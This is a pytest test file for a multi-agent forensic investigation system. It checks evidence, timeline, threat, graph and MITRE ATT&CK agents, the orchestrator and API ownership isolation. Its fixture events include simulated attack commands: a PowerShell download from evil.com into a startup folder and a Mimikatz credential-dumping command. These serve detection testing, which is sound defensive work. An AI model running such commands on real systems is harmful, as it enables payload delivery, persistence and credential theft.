"""Phase 3 Multi-Agent Forensic Investigation tests.

Tests:
  - Controlled Agent Tools + automatic logging + ownership enforcement
  - LLM Abstraction (deterministic development mode + env-driven provider factory)
  - Agent 1: Evidence Agent
  - Agent 2: Timeline Agent (ordering, clusters, sequences, gaps)
  - Agent 3: Threat Analysis Agent (hypotheses with evidence_ids, never auto-verified)
  - Agent 4: Graph Investigation Agent (attack paths, lateral movement, chains)
  - Agent 5: MITRE ATT&CK Agent (evidence-grounded mappings, negative benign check)
  - AgentOrchestrator (state machine, conditional insufficient-evidence skipping, AgentTrace, Research Metrics, Findings)
  - Phase 3 HTTP APIs (/agents/status, /agents/run, /agents/runs, /findings, /mitre) + ownership isolation
"""
import io
import json

import pytest

from app.agents import (
    AgentOrchestrator,
    AgentToolRegistry,
    EvidenceAgent,
    GraphAgent,
    InvestigationState,
    MitreAgent,
    ThreatAgent,
    TimelineAgent,
)
from app.api.vector_index import get_embedder
from app.core.config import Settings
from app.database import SessionLocal
from app.llm import DeterministicLLMProvider, OpenAICompatibleLLMProvider, get_llm_provider
from app.main import app
from app.models.agent_trace import AgentRun, AgentTrace
from app.models.finding import Finding
from tests.test_retrieval_api import HashingEmbedder

WINDOWS_CASE_EVENTS = [
    {
        "id": "win-01",
        "timestamp": "2026-03-10T08:00:00Z",
        "event_type": "login_success",
        "host": "HOST-01",
        "user": "alice",
        "source_ip": "10.10.1.25",
        "session_id": "S-301",
    },
    {
        "id": "win-02",
        "timestamp": "2026-03-10T08:02:00Z",
        "event_type": "process_creation",
        "host": "HOST-01",
        "user": "alice",
        "process_name": "winword.exe",
        "parent_process": "explorer.exe",
        "file_path": "C:\\Users\\alice\\Documents\\report.docx",
    },
    {
        "id": "win-03",
        "timestamp": "2026-03-10T08:03:00Z",
        "event_type": "process_creation",
        "host": "HOST-01",
        "user": "alice",
        "process_name": "powershell.exe",
        "parent_process": "winword.exe",
        "command_line": "powershell.exe -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA",
        "destination_ip": "198.51.100.77",
        "file_path": "C:\\Users\\alice\\AppData\\Local\\Temp\\stage2.exe",
    },
    {
        "id": "win-04",
        "timestamp": "2026-03-10T08:04:00Z",
        "event_type": "file_download",
        "host": "HOST-01",
        "user": "alice",
        "process_name": "powershell.exe",
        "command_line": "powershell.exe Invoke-WebRequest http://evil.com/dropper.ps1 -OutFile C:\\Users\\alice\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\persist.ps1",
        "destination_ip": "198.51.100.77",
        "file_path": "C:\\Users\\alice\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\persist.ps1",
    },
    {
        "id": "win-05",
        "timestamp": "2026-03-10T08:50:00Z",
        "event_type": "login_success",
        "host": "HOST-02",
        "user": "alice",
        "source_ip": "198.51.100.77",
    },
    {
        "id": "win-06",
        "timestamp": "2026-03-10T08:52:00Z",
        "event_type": "process_creation",
        "host": "HOST-02",
        "user": "alice",
        "process_name": "mimikatz.exe",
        "parent_process": "cmd.exe",
        "command_line": "mimikatz.exe sekurlsa::logonpasswords",
    },
]
WIN_BYTES = json.dumps(WINDOWS_CASE_EVENTS).encode()

BENIGN_EVENTS = [
    {
        "id": "benign-01",
        "timestamp": "2026-03-11T09:00:00Z",
        "event_type": "login_success",
        "host": "HOST-99",
        "user": "bob",
        "source_ip": "10.0.0.5",
    }
]


@pytest.fixture()
def db():
    s = SessionLocal()
    try:
        yield s
    finally:
        s.close()


@pytest.fixture()
def windows_case(client, make_user, login):
    user = make_user()
    headers = login(user.email)
    inv = client.post(
        "/api/investigations",
        json={"case_id": "CASE-WIN-P3", "case_name": "Windows Compromise", "host": "HOST-01"},
        headers=headers,
    )
    assert inv.status_code == 201, inv.text
    inv_id = inv.json()["id"]

    up = client.post(
        f"/api/investigations/{inv_id}/evidence/upload",
        files={"file": ("windows_events.json", io.BytesIO(WIN_BYTES), "application/json")},
        headers=headers,
    )
    assert up.status_code == 200, up.text

    embedder = HashingEmbedder("test-hash-embedder")
    app.dependency_overrides[get_embedder] = lambda: embedder
    try:
        b = client.post(f"/api/investigations/{inv_id}/vector-index/build", headers=headers)
        assert b.status_code == 200, b.text
        yield client, headers, user.id, inv_id, embedder
    finally:
        app.dependency_overrides.pop(get_embedder, None)


def test_llm_abstraction_deterministic_and_env_config():
    det = get_llm_provider(Settings(_env_file=None, environment="test", llm_provider="auto", llm_api_key=None))
    assert isinstance(det, DeterministicLLMProvider)
    assert det.is_deterministic is True
    resp = det.generate("sys", "usr", context_data={"summary": "grounded test"})
    assert resp.mode == "deterministic"
    assert "Deterministic Development Mode" in resp.content

    ext = get_llm_provider(
        Settings(
            _env_file=None,
            environment="test",
            llm_provider="openai_compatible",
            llm_api_key="sk-test-placeholder",
            llm_model="gpt-4o-mini",
        )
    )
    assert isinstance(ext, OpenAICompatibleLLMProvider)
    assert ext.is_deterministic is False
    assert ext.config.model == "gpt-4o-mini"


def test_controlled_tools_and_all_five_agents(db, windows_case, make_user):
    _client, _headers, uid, inv_id, embedder = windows_case
    other = make_user()
    with pytest.raises(PermissionError):
        AgentToolRegistry(db, inv_id, other.id, embedder=embedder)

    tools = AgentToolRegistry(db, inv_id, uid, embedder=embedder)
    llm = DeterministicLLMProvider()
    state = InvestigationState(query="What happened on HOST-01?", investigation_id=inv_id)

    # 1. Evidence Agent
    ev_res = EvidenceAgent().run(state, tools, llm)
    assert ev_res.agent == "evidence_agent"
    assert ev_res.payload["observations"]
    assert len(ev_res.evidence_ids) == len(WINDOWS_CASE_EVENTS)
    assert ev_res.confidence > 0.0
    assert not state.insufficient_evidence

    # 2. Timeline Agent
    tl_res = TimelineAgent().run(state, tools, llm)
    assert tl_res.agent == "timeline_agent"
    assert len(tl_res.payload["timeline"]) == len(WINDOWS_CASE_EVENTS)
    assert tl_res.payload["clusters"]
    assert tl_res.payload["suspicious_sequences"]
    # Temporal gap between 08:04 and 08:50 (46 min > 30 min) and missing explorer.exe parent
    assert tl_res.payload["gaps"]

    # 3. Threat Agent
    th_res = ThreatAgent().run(state, tools, llm)
    assert th_res.agent == "threat_agent"
    assert th_res.payload["claim_type"] == "HYPOTHESIS"
    hyps = th_res.payload["hypotheses"]
    assert hyps
    assert all(h["status"] == "HYPOTHESIS" and len(h["evidence_ids"]) > 0 for h in hyps)

    # 4. Graph Agent
    gr_res = GraphAgent().run(state, tools, llm)
    assert gr_res.agent == "graph_agent"
    assert gr_res.payload["nodes"] and gr_res.payload["edges"] and gr_res.payload["paths"]
    # alice logged into HOST-01 & HOST-02; 198.51.100.77 linked across hosts
    assert gr_res.payload["lateral_movement_paths"]

    # 5. MITRE ATT&CK Agent
    mt_res = MitreAgent().run(state, tools, llm)
    assert mt_res.agent == "mitre_agent"
    mapped_ids = {m["technique_id"] for m in mt_res.payload["mitre_mappings"]}
    assert {"T1059.001", "T1027", "T1204.002", "T1105", "T1547.001", "T1003"} <= mapped_ids
    for m in mt_res.payload["mitre_mappings"]:
        assert m["technique_name"] and m["reason"] and m["supporting_evidence_ids"]

    # Every tool call was logged
    assert tools.logs
    tool_names = {t.tool_name for t in tools.logs}
    assert {"search_evidence", "get_timeline", "get_attack_paths", "search_graph", "get_mitre_technique"} <= tool_names

    # Direct checks for get_entity & get_related_events tools
    ps_ent = tools.get_entity(name="powershell.exe")
    assert ps_ent is not None and ps_ent["source_event_ids"]
    rel_evs = tools.get_related_events(host="HOST-01")
    assert len(rel_evs) == 4


def test_mitre_agent_does_not_hallucinate_on_benign_login(client, make_user, login, db):
    user = make_user()
    headers = login(user.email)
    inv_id = client.post("/api/investigations", json={"case_name": "Benign Case"}, headers=headers).json()["id"]
    client.post(
        f"/api/investigations/{inv_id}/evidence/upload",
        files={"file": ("benign.json", io.BytesIO(json.dumps(BENIGN_EVENTS).encode()), "application/json")},
        headers=headers,
    )
    tools = AgentToolRegistry(db, inv_id, user.id, embedder=HashingEmbedder("test"))
    state = InvestigationState(query="Any suspicious PowerShell?", investigation_id=inv_id)
    state.timeline = tools.get_timeline()
    mt_res = MitreAgent().run(state, tools, DeterministicLLMProvider())
    assert mt_res.payload["mitre_mappings"] == []


def test_orchestrator_end_to_end_traces_findings_and_apis(db, windows_case, make_user, login):
    client, headers, _uid, inv_id, embedder = windows_case
    app.dependency_overrides[get_embedder] = lambda: embedder
    try:
        # 1. Agent system status
        st = client.get("/api/agents/status", headers=headers)
        assert st.status_code == 200
        assert st.json()["is_deterministic"] is True
        assert len(st.json()["agents"]) == 5

        # 2. Run controlled multi-agent investigation via API
        run_resp = client.post(
            f"/api/investigations/{inv_id}/agents/run",
            json={"query": "What happened on HOST-01?"},
            headers=headers,
        )
        assert run_resp.status_code == 200, run_resp.text
        body = run_resp.json()
        assert body["status"] == "completed"
        assert body["llm_mode"] == "deterministic"
        assert [t["agent_name"] for t in body["traces"]] == [
            "evidence_agent",
            "timeline_agent",
            "threat_agent",
            "graph_agent",
            "mitre_agent",
        ]
        assert all(t["status"] == "completed" and t["start_time"] and t["end_time"] for t in body["traces"])

        # Research metrics recorded accurately
        metrics = body["research_metrics"]
        assert metrics["findings_generated"] == len(body["findings"]) > 0
        assert metrics["unsupported_claims"] == 0
        assert metrics["total_tool_calls"] >= 5

        # Findings distinguish OBSERVATION, HYPOTHESIS, FINDING and cite evidence_ids
        claim_types = {f["claim_type"] for f in body["findings"]}
        assert {"OBSERVATION", "HYPOTHESIS", "FINDING"} <= claim_types
        for f in body["findings"]:
            assert f["evidence_ids"], f"Finding {f['title']} missing evidence_ids"
            assert f["status"] in ("HYPOTHESIS", "SUPPORTED", "REQUIRES_REVIEW")

        # Persisted in DB and readable via list/detail/findings/mitre APIs
        run_id = body["id"]
        assert db.get(AgentRun, run_id) is not None
        assert db.query(AgentTrace).filter_by(run_id=run_id).count() == 5
        assert db.query(Finding).filter_by(run_id=run_id).count() == len(body["findings"])

        assert len(client.get(f"/api/investigations/{inv_id}/agents/runs", headers=headers).json()) >= 1
        assert client.get(f"/api/investigations/{inv_id}/agents/runs/{run_id}", headers=headers).status_code == 200
        assert len(client.get(f"/api/investigations/{inv_id}/findings", headers=headers).json()) == len(body["findings"])
        assert len(client.get("/api/findings", headers=headers).json()) >= len(body["findings"])
        assert len(client.get("/api/agents/runs", headers=headers).json()) >= 1
        mitre_resp = client.get("/api/mitre", params={"investigation_id": inv_id}, headers=headers)
        assert mitre_resp.status_code == 200
        assert any(m["technique_id"] == "T1059.001" for m in mitre_resp.json())

        # Ownership isolation
        other_headers = login(make_user().email)
        assert client.post(
            f"/api/investigations/{inv_id}/agents/run",
            json={"query": "What happened?"},
            headers=other_headers,
        ).status_code == 404
        assert client.get(f"/api/investigations/{inv_id}/findings", headers=other_headers).status_code == 404
        assert client.get(f"/api/investigations/{inv_id}/agents/runs/{run_id}", headers=other_headers).status_code == 404
    finally:
        app.dependency_overrides.pop(get_embedder, None)


def test_orchestrator_conditional_skip_when_insufficient_evidence(client, make_user, login):
    user = make_user()
    headers = login(user.email)
    inv_id = client.post("/api/investigations", json={"case_name": "Empty Case"}, headers=headers).json()["id"]

    app.dependency_overrides[get_embedder] = lambda: HashingEmbedder("test")
    try:
        resp = client.post(
            f"/api/investigations/{inv_id}/agents/run",
            json={"query": "What happened on HOST-01?"},
            headers=headers,
        )
        assert resp.status_code == 200, resp.text
        body = resp.json()
        assert body["status"] == "insufficient_evidence"
        assert body["findings"] == []
        by_name = {t["agent_name"]: t["status"] for t in body["traces"]}
        assert by_name["evidence_agent"] == "completed"
        for downstream in ("timeline_agent", "threat_agent", "graph_agent", "mitre_agent"):
            assert by_name[downstream] == "skipped"
    finally:
        app.dependency_overrides.pop(get_embedder, None)


def test_multi_agent_queries_return_distinct_query_specific_findings(client, make_user, login):
    from pathlib import Path

    user = make_user()
    headers = login(user.email)
    inv_id = client.post(
        "/api/investigations",
        json={"case_name": "Query Specificity Case", "host": "HOST-FIN-01"},
        headers=headers,
    ).json()["id"]

    case1_dir = Path(__file__).resolve().parents[2] / "data" / "sample_logs" / "case1_phishing_macro_c2"
    for fname in ("sysmon_endpoint.xml", "proxy_egress.csv", "windows_security.jsonl"):
        up = client.post(
            f"/api/investigations/{inv_id}/evidence/upload",
            files={"file": (fname, io.BytesIO((case1_dir / fname).read_bytes()), "application/octet-stream")},
            headers=headers,
        )
        assert up.status_code == 200, up.text

    app.dependency_overrides[get_embedder] = lambda: HashingEmbedder("test")
    try:
        assert client.post(f"/api/investigations/{inv_id}/vector-index/build", headers=headers).status_code == 200

        # Query A: Scheduled persistence only
        r_pers = client.post(
            f"/api/investigations/{inv_id}/agents/run",
            json={"query": "Were any scheduled tasks or startup persistence artifacts created?"},
            headers=headers,
        )
        assert r_pers.status_code == 200
        pers_data = r_pers.json()
        pers_titles = {f["title"] for f in pers_data["findings"]}
        pers_mitre = {m["technique_id"] for m in (pers_data["state_snapshot"].get("mitre_mappings") or [])}

        # Query B: External network C2 connections only
        r_net = client.post(
            f"/api/investigations/{inv_id}/agents/run",
            json={"query": "Show external outbound C2 connections to 203.0.113.44"},
            headers=headers,
        )
        assert r_net.status_code == 200
        net_data = r_net.json()
        net_titles = {f["title"] for f in net_data["findings"]}
        net_mitre = {m["technique_id"] for m in (net_data["state_snapshot"].get("mitre_mappings") or [])}

        # Query C: Benign chrome activity only
        r_ben = client.post(
            f"/api/investigations/{inv_id}/agents/run",
            json={"query": "Check benign chrome.exe browser traffic"},
            headers=headers,
        )
        assert r_ben.status_code == 200
        ben_data = r_ben.json()
        ben_hyps = [f for f in ben_data["findings"] if f["claim_type"] == "HYPOTHESIS"]

        assert "Suspected Boot/Logon Persistence Mechanism" in pers_titles
        assert "Suspected External C2 / Payload Retrieval Activity" in net_titles
        assert "Suspected Boot/Logon Persistence Mechanism" not in net_titles
        assert pers_mitre != net_mitre
        assert "T1547.001" in pers_mitre
        assert ben_hyps == []
    finally:
        app.dependency_overrides.pop(get_embedder, None)
